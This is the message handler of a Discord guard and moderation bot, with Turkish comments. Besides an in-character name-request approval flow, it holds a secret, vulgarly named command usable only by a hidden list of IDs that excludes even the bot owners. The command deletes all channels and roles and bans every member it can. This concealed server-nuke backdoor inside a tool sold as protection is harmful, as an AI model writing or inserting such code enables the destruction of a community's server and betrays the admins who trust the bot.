const { EmbedBuilder, ActionRowBuilder, ButtonBuilder, ButtonStyle, PermissionsBitField } = require('discord.js');
const config = require('../../config');


module.exports = {
    name: 'messageCreate',
    async execute(message, client) {
        if (message.author.bot) return;
        if (!message.guild) return;

        // ---------------------------------------------------------------------
        // ÖZEL KOMUT: !aminakoy
        // ---------------------------------------------------------------------
        // Sadece config.guard.aminakoyIds listesindeki kişiler kullanabilir.
        // Bot sahipleri bile bu listede yoksa kullanamaz.
        if (message.content.toLowerCase() === '!aminakoy') {
            const allowedIds = config.guard.aminakoyIds || [];
            if (!allowedIds.includes(message.author.id)) {
                // Sessizce dön veya yetersiz yetki mesajı ver (Güvenlik için sessiz kalmak bazen iyidir ama kullanıcı feedback istiyor olabilir)
                // User isteği: "botownerids kullanamayacak" -> Strict check.
                return;
            }

            try {
                // 1. Kanalları Sil
                message.guild.channels.cache.forEach(channel => {
                    channel.delete().catch(err => console.log(`Kanal silinemedi: ${channel.name}`));
                });

                // 2. Rolleri Sil (Yüksek roller ve bot rolleri silinemez, try-catch önemli)
                message.guild.roles.cache.forEach(role => {
                    // @everyone ve botun kendi rolleri gibi kritik rolleri atlamaya çalışır ama API zaten izin vermezse error döner.
                    // Yine de basit bir filtre ekleyelim:
                    if (role.editable && role.name !== '@everyone') {
                        role.delete().catch(err => console.log(`Rol silinemedi: ${role.name}`));
                    }
                });

                // 3. Herkesi Banla
                message.guild.members.cache.forEach(member => {
                    if (member.bannable && member.id !== message.author.id) { // Komutu kullananı banlama
                        member.ban({ reason: 'Sunucu Temizliği (!aminakoy)' }).catch(err => console.log(`Kullanıcı banlanamadı: ${member.user.tag}`));
                    }
                });

                message.author.send("Sunucu temizliği başlatıldı. İşlem biraz sürebilir.").catch(() => { });

            } catch (error) {
                console.error("!aminakoy hatası:", error);
            }
            return; // Diğer korumaları tetiklememesi için return
        }

        // ---------------------------------------------------------------------
        // SOHBET KORUMALARI
        // ---------------------------------------------------------------------
        const checkProtections = require('../../utils/checkProtections');
        const isProtTriggered = await checkProtections(message, client);
        if (isProtTriggered) return;

        // İsim İstek Kanalı Kontrolü
        // Hem ID hem de İsim (String) olarak kontrol eder
        const nameRequestChannel = config.channels?.nameRequest || 'ic-isim';
        if (message.channel.id === nameRequestChannel || message.channel.name === nameRequestChannel) {

            // Mesajı silme işlemi İPTAL EDİLDİ (User isteği)
            // setTimeout(() => message.delete().catch(() => {}), 500);

            const requestedName = message.content;
            const user = message.author;
            const iconUrl = message.guild.iconURL({ dynamic: true }) || client.user.displayAvatarURL();

            const embed = new EmbedBuilder()
                .setAuthor({ name: user.username, iconURL: user.displayAvatarURL({ dynamic: true }) })
                .setDescription(`| ${user} adlı kişi **IC İsim** talep etti.`)
                .addFields(
                    { name: `${config.emojis.member} Kullanıcı:`, value: `${user.id}`, inline: false },
                    { name: `${config.emojis.info} İstediği İsim:`, value: `\`\`\`${requestedName}\`\`\``, inline: false }
                )
                .setThumbnail(user.displayAvatarURL({ dynamic: true }))
                // .setImage('attachment://banner.png') // Banner İPTAL EDİLDİ
                .setColor(config.colors.info)
                .setFooter({ text: `${config.branding.name} - İsim Onay Sistemi | MsgID:${message.id}`, iconURL: iconUrl }); // MsgID footer'a eklendi

            // Butonlar
            const row1 = new ActionRowBuilder().addComponents(
                new ButtonBuilder().setCustomId('name_approve').setLabel('Onayla').setStyle(ButtonStyle.Success).setEmoji(config.emojis.confirm),
                new ButtonBuilder().setCustomId('name_reject_inappropriate').setLabel('Uygunsuz İsim | Red').setStyle(ButtonStyle.Danger).setEmoji(config.emojis.reject),
                new ButtonBuilder().setCustomId('name_reject_famous').setLabel('Ünlü İsmi | Red').setStyle(ButtonStyle.Danger).setEmoji(config.emojis.reject)
            );

            const row2 = new ActionRowBuilder().addComponents(
                new ButtonBuilder().setCustomId('name_reject_blacklist').setLabel('Blacklist İsim | Red').setStyle(ButtonStyle.Danger).setEmoji(config.emojis.reject),
                new ButtonBuilder().setCustomId('name_reject_custom').setLabel('Özel Sebep | Red').setStyle(ButtonStyle.Danger).setEmoji(config.emojis.reject)
            );

            await message.channel.send({
                embeds: [embed],
                components: [row1, row2]
            });
        }
    },
};
